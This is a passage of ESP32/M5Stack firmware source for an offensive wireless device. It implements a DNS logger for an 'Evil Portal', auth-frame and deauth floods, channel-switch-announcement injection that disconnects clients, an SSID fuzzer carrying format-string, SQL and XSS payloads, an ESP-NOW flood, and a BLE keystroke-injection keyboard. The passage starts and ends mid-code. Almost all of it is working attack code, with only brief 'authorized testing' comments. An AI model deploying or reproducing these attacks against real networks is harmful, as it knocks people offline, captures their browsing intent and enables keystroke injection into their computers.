    if (si >= 0) { int se = resp.indexOf("\r\n", si); srv = resp.substring(si + 7, se); srv.trim(); }
    int ui = resp.indexOf("USN:");
    if (ui >= 0) { int ue = resp.indexOf("\r\n", ui); usn = resp.substring(ui + 4, ue); usn.trim(); }
    // Dedup by location
    bool dup = false;
    for (int i = 0; i < ssdpCount; i++) if (ssdpDevs[i].location == loc) { dup = true; break; }
    if (!dup && loc.length()) {
      ssdpDevs[ssdpCount].location = loc;
      ssdpDevs[ssdpCount].server = srv;
      ssdpDevs[ssdpCount].usn = usn;
      ssdpDevs[ssdpCount].ip = (uint32_t)udp.remoteIP();
      ssdpCount++;
    }
  }
  udp.stop();
  ssdpBusy = false;
}

void drawSsdpScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("SSDP / UPnP", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  if (ssdpBusy) {
    M5.Lcd.setTextColor(C_ACCENT2, C_BG);
    M5.Lcd.drawString("Discovering...", 8, 34);
  } else if (ssdpCount == 0) {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString("No UPnP devices found", 8, 34);
    M5.Lcd.drawString("Need STA uplink (webhook settings)", 8, 48);
  } else {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString(String(ssdpCount) + " devices", 8, 30);
    int vis = min(ssdpCount - ssdpTop, 5);
    for (int i = 0; i < vis; i++) {
      SsdpDev &d = ssdpDevs[ssdpTop + i];
      int y = 42 + i * 18;
      uint8_t *b = (uint8_t *)&d.ip;
      char ipStr[16]; snprintf(ipStr, sizeof(ipStr), "%d.%d.%d.%d", b[0], b[1], b[2], b[3]);
      M5.Lcd.setTextColor(C_BONE, C_BG);
      M5.Lcd.drawString(ipStr, 8, y);
      M5.Lcd.setTextColor(C_MUTED, C_BG);
      String srvShort = d.server.length() ? d.server : d.usn;
      if (srvShort.length() > 20) srvShort = srvShort.substring(0, 19) + "~";
      M5.Lcd.drawString(srvShort, 110, y);
    }
  }
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("B:scroll  holdB:back", 6, 134);
  drawBloodFrame();
}

void startSsdp() {
  ssdpTop = 0;
  appState = ST_SSDP;
  drawSsdpScreen();
  ssdpRun();
  drawSsdpScreen();
}

// ======================= DNS Logger =======================
// When the Evil Portal is running, intercept DNS queries and log which domains
// connected clients are trying to reach. Shows browsing intent in real time.

void dnsLogCapture(const String &domain) {
  if (!dnsLogOn || domain.length() == 0) return;
  for (int i = 0; i < dnsLogCount; i++) {
    if (dnsLog[i].domain == domain) { dnsLog[i].hits++; return; }
  }
  if (dnsLogCount < DNSLOG_MAX) {
    dnsLog[dnsLogCount].domain = domain;
    dnsLog[dnsLogCount].hits = 1;
    dnsLogCount++;
  }
}

void drawDnsLogScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("DNS LOG", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  if (dnsLogCount == 0) {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString("Waiting for DNS queries...", 8, 36);
    M5.Lcd.drawString("Portal must be running.", 8, 50);
  } else {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString(String(dnsLogCount) + " domains", 8, 30);
    int vis = min(dnsLogCount - dnsLogTop, 7);
    for (int i = 0; i < vis; i++) {
      DnsEntry &e = dnsLog[dnsLogTop + i];
      int y = 42 + i * 13;
      String d = e.domain;
      if (d.length() > 28) d = d.substring(0, 27) + "~";
      M5.Lcd.setTextColor(C_BONE, C_BG);
      M5.Lcd.drawString(d, 8, y);
      M5.Lcd.setTextColor(C_MUTED, C_BG);
      M5.Lcd.drawString("x" + String(e.hits), 210, y);
    }
  }
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("B:scroll  holdB:back", 6, 134);
  drawBloodFrame();
}

void startDnsLog() {
  dnsLogCount = 0; dnsLogTop = 0;
  dnsLogOn = true;
  if (!portalStarted) {
    startPortal();
  }
  appState = ST_DNS_LOG;
  lastTick = millis();
  drawDnsLogScreen();
}

void stopDnsLog() {
  dnsLogOn = false;
}

// ======================= Pwnagotchi Detector =======================
// Pwnagotchis broadcast beacons with a distinctive ESSID (usually containing
// "pwn" or their JSON identity tag in a vendor-specific IE). We passively sniff
// beacons and flag any that match known patterns.

void pwnaCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *fr = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 38) return;
  uint8_t fc0 = fr[0];
  if (((fc0 >> 2) & 3) != 0 || ((fc0 >> 4) & 0xF) != 8) return;  // not a beacon
  int tp = 36;
  if (tp >= len || fr[tp] != 0) return;
  int sl = fr[tp + 1];
  if (sl < 1 || sl > 32 || tp + 2 + sl > len) return;
  char ssid[33]; memcpy(ssid, fr + tp + 2, sl); ssid[sl] = 0;
  String s = String(ssid);
  s.toLowerCase();
  bool match = (s.indexOf("pwn") >= 0 || s.indexOf("agotchi") >= 0 || s.indexOf("pwnagotchi") >= 0);
  if (!match) {
    // Check vendor-specific IEs for the pwnagotchi JSON identity tag
    int pos = tp + 2 + sl;
    while (pos + 2 < len) {
      uint8_t eid = fr[pos]; uint8_t elen = fr[pos + 1];
      if (pos + 2 + elen > len) break;
      if (eid == 0xDE && elen > 10) {
        // Look for "identity" or "pwnd" in the vendor IE payload
        for (int j = 0; j < elen - 4; j++) {
          if (fr[pos+2+j]=='p' && fr[pos+2+j+1]=='w' && fr[pos+2+j+2]=='n' && fr[pos+2+j+3]=='d') {
            match = true; break;
          }
        }
      }
      if (match) break;
      pos += 2 + elen;
    }
  }
  if (!match) return;
  int next = (pwnaHead + 1) % PWNA_Q;
  if (next == pwnaTail) return;
  memcpy(pwnaQ[pwnaHead].name, ssid, sl + 1);
  memcpy(pwnaQ[pwnaHead].bssid, fr + 10, 6);
  pwnaQ[pwnaHead].rssi = p->rx_ctrl.rssi;
  pwnaHead = next;
  pwnaNewHit = true;
}

bool pwnaDrain() {
  bool changed = false;
  while (pwnaTail != pwnaHead) {
    PwnaQPkt &q = pwnaQ[pwnaTail];
    pwnaTail = (pwnaTail + 1) % PWNA_Q;
    int found = -1;
    for (int i = 0; i < pwnaCount; i++)
      if (memcmp(pwnaList[i].bssid, q.bssid, 6) == 0) { found = i; break; }
    if (found >= 0) {
      pwnaList[found].rssi = q.rssi;
      pwnaList[found].seen = millis();
    } else if (pwnaCount < PWNA_MAX) {
      pwnaList[pwnaCount].name = String(q.name);
      memcpy(pwnaList[pwnaCount].bssid, q.bssid, 6);
      pwnaList[pwnaCount].rssi = q.rssi;
      pwnaList[pwnaCount].seen = millis();
      pwnaCount++;
      changed = true;
    }
  }
  return changed;
}

void drawPwnaScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("PWNA DETECT", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  if (pwnaCount == 0) {
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString("Scanning for Pwnagotchis...", 8, 36);
    M5.Lcd.drawString("Looks for beacons with 'pwn'", 8, 50);
    M5.Lcd.drawString("in ESSID or vendor IEs.", 8, 62);
    M5.Lcd.setTextColor(C_OK, C_BG);
    M5.Lcd.drawString("Area clear", 8, 80);
  } else {
    M5.Lcd.setTextColor(C_DANGER, C_BG);
    M5.Lcd.drawString(String(pwnaCount) + " PWNAGOTCHI DETECTED!", 8, 30);
    for (int i = 0; i < pwnaCount && i < 5; i++) {
      PwnaEntry &e = pwnaList[i];
      int y = 44 + i * 16;
      M5.Lcd.setTextColor(C_ACCENT2, C_BG);
      String lbl = e.name.length() ? e.name : "???";
      if (lbl.length() > 18) lbl = lbl.substring(0, 17) + "~";
      M5.Lcd.drawString(lbl, 8, y);
      M5.Lcd.setTextColor(C_MUTED, C_BG);
      M5.Lcd.drawString(String(e.rssi) + "dBm", 180, y);
      unsigned long ago = (millis() - e.seen) / 1000;
      M5.Lcd.drawString(String(ago) + "s", 220, y);
    }
  }
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("ch" + String((int)reconChannel) + "  holdB:back", 6, 134);
  drawBloodFrame();
}

void startPwnaDet() {
  pwnaCount = 0; pwnaHead = pwnaTail = 0; pwnaNewHit = false;
  WiFi.mode(WIFI_STA); WiFi.disconnect(false); delay(50);
  esp_wifi_set_promiscuous(true);
  wifi_promiscuous_filter_t filt;
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&pwnaCb);
  reconChannel = 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  appState = ST_PWNA_DET;
  lastHop = millis(); lastTick = millis();
  drawPwnaScreen();
}

void stopPwnaDet() {
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
}

// ======================= Auth Flood (Phantom32-inspired) =======================
// Sends a storm of open-system authentication request frames to a target AP,
// filling its association table. Uses the same scan results as Evil Twin.
// Authorized security testing only.

static uint8_t authFrame[30] = {
  0xB0, 0x00, 0x00, 0x00,              // frame control (authentication) + duration
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // dst = target BSSID (patched)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // src = random STA (patched)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // BSSID = target (patched)
  0x00, 0x00,                          // seq (patched)
  0x00, 0x00,                          // auth algorithm: open system
  0x01, 0x00,                          // auth seq number: 1 (request)
  0x00, 0x00                           // status: success
};

void drawAuthFloodScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("AUTH FLOOD", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  String tgt = (authFloodTarget >= 0 && authFloodTarget < scanCount) ? scanSsid[authFloodTarget] : "?";
  M5.Lcd.drawString("Target: " + tgt, 8, 34);
  M5.Lcd.drawString("Flooding open-system auth frames", 8, 48);
  M5.Lcd.drawString("to exhaust AP association table.", 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("AUTH FRAMES SENT", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(authFloodSent), 16, 93);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startAuthFlood() {
  if (scanCount == 0) { toastMsg("Scan first!"); return; }
  authFloodTarget = 0;
  authFloodSent = 0; lastAuthFlood = 0;
  WiFi.mode(WIFI_AP);
  WiFi.softAP("vexzord");
  reconChannel = scanCh[authFloodTarget] ? scanCh[authFloodTarget] : 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  appState = ST_AUTH_FLOOD;
  lastTick = millis();
  drawAuthFloodScreen();
}

void stopAuthFlood() {
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
}

// ======================= Deauth Storm (Phantom32-inspired) =======================
// Multi-target sustained deauth: hops through every AP discovered in the last scan
// and sends deauth bursts to each one. Covers all channels automatically.

void drawStormScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("DEAUTH STORM", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("Targets: " + String(scanCount) + " APs from last scan", 8, 34);
  M5.Lcd.drawString("Cycling deauth+disassoc on all", 8, 48);
  M5.Lcd.drawString("channels. Full-spectrum storm.", 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("DEAUTH FRAMES SENT", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(stormSent), 16, 93);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startDeauthStorm() {
  if (scanCount == 0) { toastMsg("Scan first!"); return; }
  stormSent = 0; lastStorm = 0; stormChIdx = 0;
  WiFi.mode(WIFI_AP);
  WiFi.softAP("vexzord");
  reconChannel = scanCh[0] ? scanCh[0] : 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  appState = ST_DEAUTH_STORM;
  lastTick = millis();
  drawStormScreen();
}

void stopDeauthStorm() {
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
}

// ======================= CSA Attack (Phantom32-inspired) =======================
// Channel Switch Announcement: injects beacons that carry a CSA information
// element (IE 37), telling clients the AP is moving to another channel. Clients
// that honor CSA hop away and lose connectivity. Targets a specific AP from the
// scan list. Authorized testing only.

void drawCsaScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("CSA ATTACK", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  String tgt = (csaTarget >= 0 && csaTarget < scanCount) ? scanSsid[csaTarget] : "?";
  M5.Lcd.drawString("Target: " + tgt, 8, 34);
  M5.Lcd.drawString("Injecting Channel Switch", 8, 48);
  M5.Lcd.drawString("Announcement -> ch" + String(csaNewChan), 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("CSA BEACONS SENT", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(csaSent), 16, 93);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

int buildCsaBeacon(const char *ssid, uint8_t origCh, const uint8_t *bssid, uint8_t newCh) {
  int n = buildBeacon(ssid, origCh, bssid);
  beaconBuf[n++] = 37;               // CSA element ID
  beaconBuf[n++] = 3;                // length
  beaconBuf[n++] = 1;                // channel switch mode (clients must stop TX)
  beaconBuf[n++] = newCh;            // new channel number
  beaconBuf[n++] = 1;                // switch count (immediate)
  return n;
}

void startCsaAttack() {
  if (scanCount == 0) { toastMsg("Scan first!"); return; }
  csaTarget = 0;
  csaSent = 0; lastCsa = 0;
  uint8_t origCh = scanCh[csaTarget] ? scanCh[csaTarget] : 1;
  csaNewChan = (origCh >= 11) ? 1 : origCh + 2;
  WiFi.mode(WIFI_AP);
  WiFi.softAP("vexzord");
  esp_wifi_set_channel(origCh, WIFI_SECOND_CHAN_NONE);
  appState = ST_CSA_ATTACK;
  lastTick = millis();
  drawCsaScreen();
}

void stopCsaAttack() {
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
}

// ======================= SSID Fuzzer (Phantom32-inspired) =======================
// Transmits beacons with deliberately malformed SSIDs to test how nearby APs
// and clients handle edge cases: oversized SSIDs (past 32 bytes), embedded
// nulls, format-string specifiers, Unicode torture, and empty names.

static const char* FUZZ_PATTERNS[] = {
  "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",  // 52 chars - exceeds 32 limit
  "%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s",                     // format string
  "%n%n%n%n%n%n%n%n",                                     // write-format
  "\x00\x00\x00\x00\x00\x00\x00\x00",                     // null bytes
  "'\";--DROP TABLE wifi;",                                // SQL-like
  "<script>alert(1)</script>",                             // XSS
  "\xff\xfe\xfd\xfc\xfb\xfa",                             // high bytes
  "",                                                      // empty SSID
  "\x01\x02\x03\x04\x05\x06\x07\x08",                     // control chars
  "A\x00B\x00C\x00D\x00E",                                // embedded nulls in text
};
#define FUZZ_N ((int)(sizeof(FUZZ_PATTERNS) / sizeof(FUZZ_PATTERNS[0])))

void drawFuzzScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("SSID FUZZER", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString(String(FUZZ_N) + " fuzz patterns rotating ch" + String((int)reconChannel), 8, 34);
  M5.Lcd.drawString("Oversized SSIDs, format strings,", 8, 48);
  M5.Lcd.drawString("nulls, control chars, XSS...", 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("FUZZ BEACONS SENT", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(fuzzSent), 16, 93);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

int buildFuzzBeacon(const uint8_t *payload, int payloadLen, uint8_t ch, const uint8_t *bssid) {
  int n = 0;
  beaconBuf[n++] = 0x80; beaconBuf[n++] = 0x00;
  beaconBuf[n++] = 0x00; beaconBuf[n++] = 0x00;
  for (int i = 0; i < 6; i++) beaconBuf[n++] = 0xFF;
  for (int i = 0; i < 6; i++) beaconBuf[n++] = bssid[i];
  for (int i = 0; i < 6; i++) beaconBuf[n++] = bssid[i];
  beaconBuf[n++] = 0x00; beaconBuf[n++] = 0x00;
  for (int i = 0; i < 8; i++) beaconBuf[n++] = 0x00;
  beaconBuf[n++] = 0x64; beaconBuf[n++] = 0x00;
  beaconBuf[n++] = 0x01; beaconBuf[n++] = 0x04;
  int sl = payloadLen; if (sl > 60) sl = 60;
  beaconBuf[n++] = 0x00; beaconBuf[n++] = (uint8_t)sl;
  memcpy(beaconBuf + n, payload, sl); n += sl;
  beaconBuf[n++] = 0x01; beaconBuf[n++] = 0x08;
  beaconBuf[n++] = 0x82; beaconBuf[n++] = 0x84; beaconBuf[n++] = 0x8b; beaconBuf[n++] = 0x96;
  beaconBuf[n++] = 0x24; beaconBuf[n++] = 0x30; beaconBuf[n++] = 0x48; beaconBuf[n++] = 0x6c;
  beaconBuf[n++] = 0x03; beaconBuf[n++] = 0x01; beaconBuf[n++] = ch;
  return n;
}

void startSsidFuzz() {
  WiFi.mode(WIFI_AP);
  WiFi.softAP("vexzord");
  reconChannel = 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  fuzzSent = 0; lastFuzz = 0;
  appState = ST_SSID_FUZZ;
  lastTick = millis(); lastHop = millis();
  drawFuzzScreen();
}

void stopSsidFuzz() {
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
}

// ======================= ESP-NOW Flood (Phantom32-inspired) =======================
// Floods ESP-NOW vendor action frames to the broadcast address. ESP-NOW devices
// in range see a torrent of unsolicited data, testing their receive handlers.
// Uses the ESP-IDF esp_now API for frame generation.

static uint8_t espnowPayload[200];

static void espnowSendCb(const wifi_tx_info_t *tx_info, esp_now_send_status_t status) {
  (void)tx_info; (void)status;
}

void drawEspnowScreen() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("ESPNOW FLOOD", 112, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("Broadcasting ESP-NOW frames", 8, 34);
  M5.Lcd.drawString("200-byte random payloads on", 8, 48);
  M5.Lcd.drawString("ch" + String((int)reconChannel) + " to broadcast addr", 8, 60);

  M5.Lcd.fillRoundRect(8, 78, 224, 34, 8, C_CARD);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("ESPNOW FRAMES SENT", 16, 84);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(C_COUNT, C_CARD);
  M5.Lcd.drawString(String(espnowSent), 16, 93);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("holdB:back", 6, 134);
  drawBloodFrame();
}

void startEspnowFlood() {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false);
  delay(50);
  reconChannel = 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  if (!espnowInit) {
    esp_now_init();
    esp_now_register_send_cb(espnowSendCb);
    esp_now_peer_info_t peer = {};
    memset(peer.peer_addr, 0xFF, 6);
    peer.channel = 0;
    peer.encrypt = false;
    esp_now_add_peer(&peer);
    espnowInit = true;
  }
  espnowSent = 0; lastEspnow = 0;
  appState = ST_ESPNOW_FLOOD;
  lastTick = millis(); lastHop = millis();
  drawEspnowScreen();
}

void stopEspnowFlood() {
  if (espnowInit) {
    esp_now_deinit();
    espnowInit = false;
  }
  WiFi.mode(WIFI_OFF);
}

// ======================= BLE HID keyboard (WiFi Duck over BLE) =======================
// When duckBle is true the DuckyScript interpreter sends keystrokes over BLE
// (Bluetooth keyboard) instead of USB HID. The operator still controls it
// from the same Wi-Fi web panel; only the output channel changes.

static BLECharacteristic bleKbdInput;
static uint8_t bleKbdReport[8]; // modifier, reserved, key[6]

static const uint8_t BLE_KBD_REPORT_MAP[] = {
  0x05, 0x01, 0x09, 0x06, 0xa1, 0x01, 0x85, 0x01,
  0x05, 0x07, 0x19, 0xe0, 0x29, 0xe7, 0x15, 0x00,
  0x25, 0x01, 0x75, 0x01, 0x95, 0x08, 0x81, 0x02,
  0x95, 0x01, 0x75, 0x08, 0x81, 0x01, 0x95, 0x05,
  0x75, 0x01, 0x05, 0x08, 0x19, 0x01, 0x29, 0x05,
  0x91, 0x02, 0x95, 0x01, 0x75, 0x03, 0x91, 0x01,
  0x95, 0x06, 0x75, 0x08, 0x15, 0x00, 0x25, 0x65,
  0x05, 0x07, 0x19, 0x00, 0x29, 0x65, 0x81, 0x00,
  0xc0
};

void bleKbdSend() {
  if (!bleKbdInput) return;
  bleKbdInput.setValue(bleKbdReport, sizeof(bleKbdReport));
  bleKbdInput.notify();
}

static uint8_t arduinoToHid(uint8_t k) {
  if (k >= 0x80 && k <= 0x87) return k;
  switch (k) {
    case KEY_RETURN:      return 0x28;
    case KEY_ESC:         return 0x29;
    case KEY_BACKSPACE:   return 0x2A;
    case KEY_TAB:         return 0x2B;
    case KEY_CAPS_LOCK:   return 0x39;
    case KEY_INSERT:      return 0x49;
    case KEY_HOME:        return 0x4A;
    case KEY_PAGE_UP:     return 0x4B;
    case KEY_DELETE:      return 0x4C;
    case KEY_END:         return 0x4D;
    case KEY_PAGE_DOWN:   return 0x4E;
    case KEY_RIGHT_ARROW: return 0x4F;
    case KEY_LEFT_ARROW:  return 0x50;
    case KEY_DOWN_ARROW:  return 0x51;
    case KEY_UP_ARROW:    return 0x52;
  }
  if (k >= KEY_F1 && k <= (KEY_F1 + 11)) return 0x3A + (k - KEY_F1);
  return k;
}

void bleKbdPress(uint8_t k) {
  if (k >= 0x80 && k <= 0x87) {
    bleKbdReport[0] |= (1 << (k - 0x80));
  } else {
    uint8_t hid = arduinoToHid(k);
    for (int i = 2; i < 8; i++) {
      if (bleKbdReport[i] == hid) break;
      if (bleKbdReport[i] == 0) { bleKbdReport[i] = hid; break; }
    }
  }
  bleKbdSend();
}

void bleKbdRelease(uint8_t k) {
  if (k >= 0x80 && k <= 0x87) {
    bleKbdReport[0] &= ~(1 << (k - 0x80));
  } else {
    uint8_t hid = arduinoToHid(k);
    for (int i = 2; i < 8; i++)
      if (bleKbdReport[i] == hid) { bleKbdReport[i] = 0; break; }
  }
  bleKbdSend();
}

void bleKbdReleaseAll() {
  memset(bleKbdReport, 0, sizeof(bleKbdReport));
  bleKbdSend();
}

static const uint8_t ASCII_TO_HID[] = {
  0,0,0,0,0,0,0,0, 0x2a,0x2b,0x28,0,0,0x28,0,0,
  0,0,0,0,0,0,0,0, 0,0,0,0x29,0,0,0,0,
  0x2c,0x1e,0x34,0x20,0x21,0x22,0x24,0x34,
  0x26,0x27,0x25,0x2e,0x36,0x2d,0x37,0x38,
  0x27,0x1e,0x1f,0x20,0x21,0x22,0x23,0x24,
  0x25,0x26,0x33,0x33,0x36,0x2e,0x37,0x38,
  0x1f,0x04,0x05,0x06,0x07,0x08,0x09,0x0a,
  0x0b,0x0c,0x0d,0x0e,0x0f,0x10,0x11,0x12,
  0x13,0x14,0x15,0x16,0x17,0x18,0x19,0x1a,
  0x1b,0x1c,0x1d,0x2f,0x31,0x30,0x23,0x2d,
  0x35,0x04,0x05,0x06,0x07,0x08,0x09,0x0a,
  0x0b,0x0c,0x0d,0x0e,0x0f,0x10,0x11,0x12,
  0x13,0x14,0x15,0x16,0x17,0x18,0x19,0x1a,
  0x1b,0x1c,0x1d,0x2f,0x31,0x30,0x35,0x4c
};

static const uint8_t ASCII_SHIFT[] = {
  0,0,0,0,0,0,0,0, 0,0,0,0,0,0,0,0,
  0,0,0,0,0,0,0,0, 0,0,0,0,0,0,0,0,
  0,1,1,1,1,1,1,0, 1,1,1,1,0,0,0,0,
  0,0,0,0,0,0,0,0, 0,0,1,0,1,0,1,1,
  1,1,1,1,1,1,1,1, 1,1,1,1,1,1,1,1,
  1,1,1,1,1,1,1,1, 1,1,1,0,0,0,1,1,
  0,0,0,0,0,0,0,0, 0,0,0,0,0,0,0,0,
  0,0,0,0,0,0,0,0, 0,0,0,1,1,1,1,0
};

void bleKbdWrite(uint8_t c) {
  if (c >= 128) {
    uint8_t hid = arduinoToHid(c);
    if (hid == c && c >= 0x80 && c <= 0x87) return;
    memset(bleKbdReport, 0, sizeof(bleKbdReport));
    bleKbdReport[2] = hid;
    bleKbdSend();
    delay(5);
    memset(bleKbdReport, 0, sizeof(bleKbdReport));
    bleKbdSend();
    delay(3);
    return;
  }
  uint8_t hid = ASCII_TO_HID[c];
  if (!hid && c != 0x0a && c != 0x0d) return;
  memset(bleKbdReport, 0, sizeof(bleKbdReport));
  if (ASCII_SHIFT[c]) bleKbdReport[0] = 0x02;
  bleKbdReport[2] = hid;
  bleKbdSend();
  delay(5);
  memset(bleKbdReport, 0, sizeof(bleKbdReport));
  bleKbdSend();
  delay(3);
}

void bleKbdPrint(const String &s) {
  for (unsigned int i = 0; i < s.length(); i++) bleKbdWrite((uint8_t)s[i]);
}

void bleKbdBegin() {
  BLE.begin("Vexzord KB");
  BLEServer srv = BLE.createServer();
  BLEHIDDevice hid(srv);
  hid.manufacturer("Vexzord");
